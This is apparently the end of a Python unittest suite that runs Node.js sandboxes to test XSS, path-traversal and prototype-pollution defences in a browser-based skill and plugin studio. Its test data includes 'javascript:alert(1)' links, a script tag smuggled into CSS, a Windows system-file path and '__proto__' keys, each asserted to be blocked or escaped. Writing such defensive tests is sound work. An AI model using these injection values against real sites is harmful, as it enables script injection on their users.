            "  const protoSvg = W.buildGraphSvg({\n"
            "    'workflow.json': JSON.stringify({ nodes: [{ id: 'constructor', name: 'constructor', type: 't' }, { id: 'toString', name: 'toString', type: 't' }], connections: { constructor: { main: [[{ node: 'toString' }]] } } })\n"
            "  }, 'n8n-workflow');\n"
            "\n"
            "  // 4. studio-core.js: __proto__ rejection, binary doesn't starve text, ProjectStore QuotaExceeded fallback\n"
            "  const zipRes = await C.readZipBytes(new Uint8Array(payload.zipBytes), { maxFiles: 1, maxTotalBytes: 2000 });\n"
            "  const quotaMap = {};\n"
            "  const quotaStorage = {\n"
            "    getItem: (k) => (Object.prototype.hasOwnProperty.call(quotaMap, k) ? quotaMap[k] : null),\n"
            "    setItem: (k, v) => { if (v.length > 900) throw new Error('QuotaExceededError'); quotaMap[k] = String(v); },\n"
            "    removeItem: (k) => { delete quotaMap[k]; }\n"
            "  };\n"
            "  const qCtx = { TextEncoder, TextDecoder, Uint8Array, Uint32Array, DataView, Blob, localStorage: quotaStorage };\n"
            "  qCtx.window = qCtx; qCtx.globalThis = qCtx;\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), qCtx);\n"
            "  qCtx.RBBStudioCore.ProjectStore.save({ id: 'p-old', name: 'Old', workbench: 'skill', files: { 'a.txt': 'x'.repeat(500) }, updatedAt: '2026-01-01T00:00:00Z' });\n"
            "  qCtx.RBBStudioCore.ProjectStore.save({ id: 'p-new', name: 'New', workbench: 'skill', files: { 'b.txt': 'y'.repeat(500) }, updatedAt: '2026-12-28T00:00:00Z' });\n"
            "  const afterQuotaIds = qCtx.RBBStudioCore.ProjectStore.list().map(p => p.id);\n"
            "\n"
            "  // 5. evidence-ui.js: fmtDate does not truncate 'unavailable', safeHref blocks javascript:, ok:false shows 解析失败\n"
            "  const els = {};\n"
            "  function getEl(id) {\n"
            "    if (!els[id]) {\n"
            "      const ls = {};\n"
            "      els[id] = { id, value: '', textContent: '', innerHTML: '', disabled: false, style: {}, classList: { add: () => {}, remove: () => {} }, setAttribute: () => {}, getAttribute: () => '', addEventListener: (e, f) => { (ls[e] = ls[e] || []).push(f); }, click: () => Promise.all((ls.click || []).map(f => f({ target: els[id] }))) };\n"
            "    }\n"
            "    return els[id];\n"
            "  }\n"
            "  const evCtx = {\n"
            "    URL, encodeURIComponent, setTimeout, clearTimeout,\n"
            "    RBBBrowserResearch: {\n"
            "      buildManualChecklist: () => [],\n"
            "      runResearch: async () => ({ need: 'x', verdict: 'Unverified', reason: 'r', next_action: { kind: 'a', text: 't' }, candidates: [{ repo: 'x/y', url: 'javascript:alert(1)', pushed_at: 'unavailable', license: 'MIT', scores: { activity: 'unavailable', responsiveness: 'unavailable', license: 'unavailable', contribution: 'unavailable', fit: 'unavailable', quality: 'unavailable' }, gate: 'unavailable', evidence: {} }], rounds: { round1_github_repos: { status: 'error', error: 'boom' } }, packages: [], discussions: [] }),\n"
            "      recheckVerdictMarkdown: async (md) => md === 'BAD' ? { ok: false, error: 'custom parse error' } : { ok: true, generated_at: '2026-12-29T00:00:00Z', items: [{ repo: 'good/repo', status: 'unavailable', pushed_at_before: 'unavailable', pushed_at_now: null, note: '' }] }\n"
            "    },\n"
            "    document: { getElementById: getEl, createElement: () => getEl('tmp'), body: { appendChild: () => {}, removeChild: () => {} } },\n"
            "    navigator: {}, location: { protocol: 'https:', hostname: '1-dcjiang.github.io' }\n"
            "  };\n"
            "  evCtx.window = evCtx; evCtx.globalThis = evCtx;\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(ev_ui_path))}, 'utf8'), evCtx);\n"
            "  getEl('need-input').value = 'demo';\n"
            "  await getEl('btn-discover').click();\n"
            "  await new Promise(r => setTimeout(r, 15));\n"
            "  const evWbHtml = getEl('workbench-output').innerHTML;\n"
            "  getEl('recheck-input').value = 'OK';\n"
            "  await getEl('btn-recheck').click();\n"
            "  await new Promise(r => setTimeout(r, 15));\n"
            "  const evRecheckOkHtml = getEl('recheck-output').innerHTML;\n"
            "  getEl('recheck-input').value = 'BAD';\n"
            "  await getEl('btn-recheck').click();\n"
            "  await new Promise(r => setTimeout(r, 15));\n"
            "  const evRecheckBadHtml = getEl('recheck-output').innerHTML;\n"
            "\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    npmQ, npmTextParam, longQueries: longRes.queries,\n"
            "    spoofVerdict: parsedSpoof ? parsedSpoof.verdict : null,\n"
            "    spoofCandUrl: parsedSpoof && parsedSpoof.candidates[0] ? parsedSpoof.candidates[0].url : null,\n"
            "    recheckItems: recheckSpoof.items,\n"
            "    calledUserEndpoint: calledUrls.some(u => u.includes('/user')),\n"
            "    rankVerdict: rankVerdict.verdict, rankReason: rankVerdict.reason,\n"
            "    redLicScore: redHighFit.scores.license, greenFitScore: greenMidFit.scores.fit, unlicScore: unlicCand.scores.license,\n"
            "    unknownGateVerdict: unknownGateVerdict.verdict,\n"
            "    taskPlugOk: taskPlugLint.ok, rayDevScript: rayPkg.scripts && rayPkg.scripts.dev,\n"
            "    rayCustomOk: rayCustomLint.ok, mcpbV03Arch: mcpbV03Lint.archetype, mcpbV03Ok: mcpbV03Lint.ok,\n"
            "    mcpbEmptySrvCodes: mcpbEmptySrvLint.issues.map(i => i.code),\n"
            "    taskWfOk: taskWfLint.ok, ghaSafeEnvOk: ghaSafeEnv.ok,\n"
            "    ghaHeadRefCodes: ghaHeadRef.issues.map(i => i.code),\n"
            "    ghaWarnSandboxOk: ghaWarnSandbox.ok, protoSvgHasNaN: protoSvg.includes('NaN'),\n"
            "    zipFiles: Object.keys(zipRes.files), afterQuotaIds,\n"
            "    evWbHtml, evRecheckOkHtml, evRecheckBadHtml\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run(
            [node, "-e", script],
            input=json.dumps(payload),
            capture_output=True,
            text=True,
            encoding="utf-8",
            check=True,
        )
        res = json.loads(proc.stdout)

        self.assertLessEqual(len(res["npmQ"]), 64)
        self.assertLessEqual(len(res["npmTextParam"]), 64)
        self.assertNotIn(":", res["npmTextParam"])
        self.assertEqual(res["spoofVerdict"], "Unverified")
        self.assertEqual(res["spoofCandUrl"], "")
        self.assertFalse(res["calledUserEndpoint"])
        self.assertEqual(res["recheckItems"][0]["status"], "unavailable")
        self.assertEqual(res["recheckItems"][1]["status"], "unavailable")
        self.assertEqual(res["recheckItems"][1]["note"], "pushed_at unavailable")
        self.assertEqual(res["rankVerdict"], "Join")
        self.assertIn("b/active", res["rankReason"])
        self.assertEqual(res["redLicScore"], 2)
        self.assertGreaterEqual(res["greenFitScore"], 1)
        self.assertEqual(res["unlicScore"], 0)
        self.assertEqual(res["unknownGateVerdict"], "Unverified")

        self.assertTrue(res["taskPlugOk"])
        self.assertEqual(res["rayDevScript"], "ray develop")
        self.assertTrue(res["rayCustomOk"])
        self.assertEqual(res["mcpbV03Arch"], "claude-desktop-mcpb")
        self.assertTrue(res["mcpbV03Ok"])
        self.assertIn("INVALID_MCPB_SERVER", res["mcpbEmptySrvCodes"])

        self.assertTrue(res["taskWfOk"])
        self.assertTrue(res["ghaSafeEnvOk"])
        self.assertIn("GHA_SCRIPT_INJECTION", res["ghaHeadRefCodes"])
        self.assertTrue(res["ghaWarnSandboxOk"])
        self.assertFalse(res["protoSvgHasNaN"])

        self.assertEqual(res["zipFiles"], ["README.md"])
        self.assertIn("p-new", res["afterQuotaIds"])

        self.assertNotIn("javascript:", res["evWbHtml"])
        self.assertIn("总分 unavailable", res["evWbHtml"])
        self.assertIn("pushed unavailable", res["evWbHtml"])
        self.assertNotIn("unavailabl", res["evRecheckOkHtml"].replace("unavailable", ""))
        self.assertIn("push unavailable → ?", res["evRecheckOkHtml"])
        self.assertIn("解析失败", res["evRecheckBadHtml"])
        self.assertIn("custom parse error", res["evRecheckBadHtml"])

    def test_wave2_and_wave4_frontend_and_dual_ui_mode(self):
        core_path = WEB_DIR / "assets" / "studio-core.js"
        ai_path = WEB_DIR / "assets" / "ai-client.js"
        skill_path = WEB_DIR / "assets" / "wb-skill.js"
        ui_path = WEB_DIR / "assets" / "wb-ui.js"
        app_path = WEB_DIR / "assets" / "app.js"

        ws_html = (WEB_DIR / "workshop.html").read_text(encoding="utf-8")
        idx_html = (WEB_DIR / "index.html").read_text(encoding="utf-8")
        root_html = (ROOT / "index.html").read_text(encoding="utf-8")
        for token in (
            'data-ui-mode="simple"',
            'id="ws-ui-mode-switch"',
            'id="ws-simple-guide"',
            'id="ws-simple-code-toggle"',
            'id="ws-editor-wrap"',
        ):
            self.assertIn(token, ws_html)
        for token in (
            'data-ui-mode="simple"',
            'id="ui-mode-switch"',
            'id="simple-guide-banner"',
            'id="content-section"',
            'id="verify-section"',
        ):
            self.assertIn(token, idx_html)
        self.assertIn("web/workshop.html?mode=simple", root_html)
        self.assertIn("web/workshop.html?mode=detail", root_html)

        node = shutil.which("node")
        if not node:
            self.skipTest("node not available")

        script = (
            "const fs = require('fs');\n"
            "const vm = require('vm');\n"
            "const ctx = { URL, encodeURIComponent, TextEncoder, TextDecoder, Uint8Array, Uint32Array, DataView, Blob, setTimeout, clearTimeout, AbortController };\n"
            "ctx.window = ctx; ctx.globalThis = ctx;\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(core_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ai_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(skill_path))}, 'utf8'), ctx);\n"
            f"vm.runInNewContext(fs.readFileSync({json.dumps(str(ui_path))}, 'utf8'), ctx);\n"
            "const A = ctx.RBBAiClient, S = ctx.RBBSkillWorkbench, U = ctx.RBBUIWorkbench;\n"
            "(async () => {\n"
            "  // 1. ai-client.js hardening\n"
            "  const badDrive = A.sanitizeRelativePath('/C:/Windows/win.ini');\n"
            "  const badProto = A.sanitizeRelativePath('__proto__');\n"
            "  let badSchemeErr = '';\n"
            "  try { A.buildRequest({ provider: 'custom', baseUrl: 'api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-123456' }, [{ role: 'user', content: 'hi' }]); } catch (e) { badSchemeErr = e.message; }\n"
            "  let blankCustomErr = '';\n"
            "  try { A.buildRequest({ provider: 'custom', baseUrl: '', model: '', apiKey: 'sk-123456' }, [{ role: 'user', content: 'hi' }]); } catch (e) { blankCustomErr = e.message; }\n"
            "  const azureReq = A.buildRequest({ provider: 'custom', baseUrl: 'https://example.azure.com/openai?api-version=2024-06-01', model: 'gpt-4o-mini', apiKey: 'sk-123456' }, [{ role: 'user', content: 'hi' }]);\n"
            "  const http200Err = await A.testConnection({ provider: 'openai', baseUrl: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: 'sk-testkey' }, { fetchImpl: async () => ({ ok: true, status: 200, text: async () => JSON.stringify({ error: { message: 'quota exceeded' } }) }) });\n"
            "  const plugPrompt = A.buildSystemPrompt('plugin', 'raycast-extension');\n"
            "\n"
            "  // 2. wb-skill.js hardening\n"
            "  const longGoalSkill = S.scaffold({ name: 'mask-internationalization', archetype: 'guardrail-skill', goal: 'A'.repeat(420) });\n"
            "  const maskLint = S.lint(longGoalSkill.files, { strict: true });\n"
            "  const chatCompiled = S.compileForHost(longGoalSkill.files['SKILL.md'], { slug: 'chatgpt', name: 'ChatGPT', variant: 'chat_prompt', target: 'Custom', budget: { unit: 'chars', field: 'file', limit: 1500 } });\n"
            "  const bytesCompiled = S.compileForHost('---\\nname: zh-demo\\nlicense: MIT\\ndescription: 中文描述\\n---\\n# 标题\\n中文正文内容\\n', { slug: 'b', name: 'B', variant: 'agents_md', target: 'AGENTS.md', budget: { unit: 'bytes', field: 'file', limit: 200 } });\n"
            "  const longNameFixed = S.autoFix({ 'SKILL.md': '---\\nname: ' + 'a'.repeat(75) + '\\nlicense: MIT\\ndescription: ok\\n---\\n# x\\n' });\n"
            "  const longNameLint = S.lint(longNameFixed.files, { strict: true });\n"
            "  const toolScaf = S.scaffold({ name: 'demo-tool', archetype: 'tool-skill', goal: 'Run CLI' });\n"
            "  const toolSandbox = S.runSandbox(toolScaf.files, { strict: true });\n"
            "\n"
            "  // 3. wb-ui.js hardening\n"
            "  const previewHtml = U.buildPreviewHtml({ 'index.html': '<!doctype html><html><head><title>x</title></head><body><script src=\"app.js\"></script></body></html>', 'styles.css': 'body{}</style ><script>alert(1)</script>', 'app.js': 'const s = \"</script >\";' });\n"
            "  const wcScaf = U.scaffold({ name: '2026-widget', archetype: 'web-component', goal: 'Demo' });\n"
            "  const cdnLint = U.lint({ 'index.html': '<!doctype html><html><head><title>t</title><script src=//cdn.example.com/a.js></script></head><body></body></html>', 'styles.css': 'body{background:url(https://cdn.example.com/x.png)}', 'app.js': '' });\n"
            "  const headerFix = U.autoFix({ 'index.html': '<html><body><header>Top</header></body></html>' });\n"
            "\n"
            "  // 4. app.js hardening + Simple/Detail mode toggle\n"
            "  const storageMap = {};\n"
            "  const modeBtns = [0, 1].map((idx) => ({\n"
            "    attrs: { 'data-ui-mode': idx === 0 ? 'simple' : 'detail' },\n"
            "    classList: { toggle: () => {} },\n"
            "    getAttribute(k) { return this.attrs[k] || ''; },\n"
            "    setAttribute(k, v) { this.attrs[k] = String(v); }\n"
            "  }));\n"
            "  const els = {};\n"
            "  const docListeners = {};\n"
            "  function getEl(id) {\n"
            "    if (!els[id]) {\n"
            "      const ls = {};\n"
            "      els[id] = { id, value: '', textContent: '', innerHTML: '', style: { display: 'none' }, attrs: {}, setAttribute(k, v) { this.attrs[k] = String(v); }, getAttribute(k) { return this.attrs[k] || ''; }, addEventListener: (e, f) => { (ls[e] = ls[e] || []).push(f); }, trigger: (e, ev) => (ls[e] || []).forEach(f => f(ev || { target: els[id] })) };\n"
            "    }\n"
            "    return els[id];\n"
            "  }\n"
            "  const bodyAttrs = {};\n"
            "  const appCtx = {\n"
            "    URL, encodeURIComponent, setTimeout, clearTimeout,\n"
            "    HOSTS: [\n"
            "      { slug: 'claude-code', name: 'Claude Code', class: 'A', variant: 'skill_dir', target: '.claude/skills/rbb/', path: 'dist/claude-code/skill/SKILL.md', paths: { win: '%USERPROFILE%\\\\.claude\\\\skills\\\\rbb', mac: '~/.claude/skills/rbb', linux: '~/.claude/skills/rbb' }, budget: { unit: 'chars', field: 'description', limit: 500, used: 100 }, verified_at: '2020-01-01T00:00:00Z', source_url: 'javascript:alert(1)' },\n"
            "      { slug: 'chatgpt', name: 'ChatGPT', class: 'C', variant: 'chat_prompt', target: 'Custom Instructions', path: 'dist/chatgpt/chat_prompt.md', budget: { unit: 'chars', field: 'file', limit: 1500, used: 800 }, verified_at: '2026-12-25', source_url: 'https://openai.com' }\n"
            "    ],\n"
            "    PREVIEW_LINES: { 'claude-code': ['line1', 'line2'], 'chatgpt': ['prompt'] },\n"
            "    localStorage: { getItem: (k) => storageMap[k] || null, setItem: (k, v) => { storageMap[k] = String(v); } },\n"
            "    location: { search: '' },\n"
            "    document: {\n"
            "      body: { setAttribute: (k, v) => { bodyAttrs[k] = String(v); }, getAttribute: (k) => bodyAttrs[k] || '' },\n"
            "      getElementById: getEl,\n"
            "      querySelectorAll: (sel) => sel.includes('ui-mode-switch') ? modeBtns : [],\n"
            "      addEventListener: (e, f) => { (docListeners[e] = docListeners[e] || []).push(f); }\n"
            "    }\n"
            "  };\n"
            "  appCtx.window = appCtx; appCtx.globalThis = appCtx;\n"
            f"  vm.runInNewContext(fs.readFileSync({json.dumps(str(app_path))}, 'utf8'), appCtx);\n"
            "  const initialAppMode = bodyAttrs['data-ui-mode'];\n"
            "  const installHtml = getEl('install-card').innerHTML;\n"
            "  getEl('search').value = 'c';\n"
            "  getEl('search').trigger('input', { target: getEl('search') });\n"
            "  const classCListHtml = getEl('host-list').innerHTML;\n"
            "  (docListeners.click || []).forEach(f => f({ target: { closest: (sel) => sel.includes('data-ui-mode') ? modeBtns[1] : null } }));\n"
            "  const toggledAppMode = bodyAttrs['data-ui-mode'];\n"
            "\n"
            "  process.stdout.write(JSON.stringify({\n"
            "    badDrive, badProto, badSchemeErr, blankCustomErr, azureUrl: azureReq.url,\n"
            "    http200Ok: http200Err.ok, plugPromptHasRaycast: plugPrompt.includes('src/index.tsx'),\n"
            "    maskLintOk: maskLint.ok, chatLen: chatCompiled.content.length, chatOk: chatCompiled.budget.ok,\n"
            "    bytesUsed: bytesCompiled.budget.used, bytesCharsLen: bytesCompiled.content.length,\n"
            "    longNameLintOk: longNameLint.ok, toolSandboxNeedsConfirm: toolSandbox.needs_confirmation,\n"
            "    previewHasCsp: previewHtml.includes('Content-Security-Policy'),\n"
            "    previewEscapedStyle: !previewHtml.includes('</style ><script>'),\n"
            "    wcJs: wcScaf.files['app.js'], cdnCodes: cdnLint.issues.map(i => i.code),\n"
            "    headerFixedHtml: headerFix.files['index.html'],\n"
            "    initialAppMode, toggledAppMode, storedMode: storageMap.rbb_ui_mode,\n"
            "    installHtml, classCListHtml\n"
            "  }));\n"
            "})().catch(err => { console.error(err); process.exit(1); });\n"
        )
        proc = subprocess.run([node, "-e", script], capture_output=True, text=True, encoding="utf-8", check=True)
        res = json.loads(proc.stdout)

        self.assertEqual(res["badDrive"], "")
        self.assertEqual(res["badProto"], "")
        self.assertTrue(res["badSchemeErr"])
        self.assertTrue(res["blankCustomErr"])
        self.assertIn("/chat/completions?api-version=2024-06-01", res["azureUrl"])
        self.assertFalse(res["http200Ok"])
        self.assertTrue(res["plugPromptHasRaycast"])

        self.assertTrue(res["maskLintOk"])
        self.assertLessEqual(res["chatLen"], 1500)
        self.assertTrue(res["chatOk"])
        self.assertGreater(res["bytesUsed"], res["bytesCharsLen"])
        self.assertTrue(res["longNameLintOk"])
        self.assertFalse(res["toolSandboxNeedsConfirm"])

        self.assertTrue(res["previewHasCsp"])
        self.assertTrue(res["previewEscapedStyle"])
        self.assertIn("rbb-2026-widget", res["wcJs"])
        self.assertIn("textContent", res["wcJs"])
        self.assertGreaterEqual(res["cdnCodes"].count("EXTERNAL_CDN_ASSET"), 2)
        self.assertIn("<head>", res["headerFixedHtml"])
        self.assertNotIn("<header>\n<meta", res["headerFixedHtml"])

        self.assertEqual(res["initialAppMode"], "simple")
        self.assertEqual(res["toggledAppMode"], "detail")
        self.assertEqual(res["storedMode"], "detail")
        self.assertNotIn("javascript:", res["installHtml"])
        self.assertIn("PowerShell", res["installHtml"])
        self.assertIn("Copy-Item -Recurse -Confirm", res["installHtml"])
        self.assertIn("超过 180 天待复核", res["installHtml"])
        self.assertIn("chatgpt", res["classCListHtml"])
        self.assertNotIn("claude-code", res["classCListHtml"])


if __name__ == "__main__":
    unittest.main()
